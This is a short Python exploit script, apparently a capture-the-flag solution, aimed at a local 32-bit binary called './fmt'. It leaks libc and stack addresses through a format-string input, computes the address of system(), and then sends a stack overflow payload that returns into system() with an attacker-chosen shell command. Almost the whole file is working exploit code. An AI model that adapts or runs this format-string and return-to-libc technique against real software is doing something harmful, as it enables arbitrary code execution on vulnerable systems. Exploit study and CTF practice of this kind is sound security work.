import subprocess, struct, sys, time
p32=lambda x: struct.pack('<I', x&0xffffffff)
STDIN_OFF=0x2365a0; SYSTEM_OFF=0x53d20
p=subprocess.Popen(['./fmt'], stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
def ru(m):
    b=b''
    while m not in b:
        c=p.stdout.read(1)
        if not c: break
        b+=c
    return b
ru(b'Leak> ')
p.stdin.write(b'%2$p.%6$p\n'); p.stdin.flush()
line=p.stdout.readline()
a,b=line.strip().split(b'.'); libc=int(a,16)-STDIN_OFF; system=libc+SYSTEM_OFF; buf=int(b,16)-0x5c
cmd=b'id; echo FD0:; ls -l /proc/$$/fd/0; cat /proc/$$/fdinfo/0; sleep 2; echo DONE'
print("libc=%#x system=%#x buf=%#x"%(libc,system,buf),file=sys.stderr)
ru(b'Overflow> ')
pay=cmd+b'\x00'+b'A'*(108-len(cmd)-1)+p32(0xdeadbeef)+p32(system)+p32(0xdeadbeef)+p32(buf)
p.stdin.write(pay+b'\n'); p.stdin.flush()
time.sleep(3.0)
print("rc=",p.poll(),file=sys.stderr)
import os
os.set_blocking(p.stdout.fileno(),False)
sys.stdout.buffer.write(p.stdout.read())
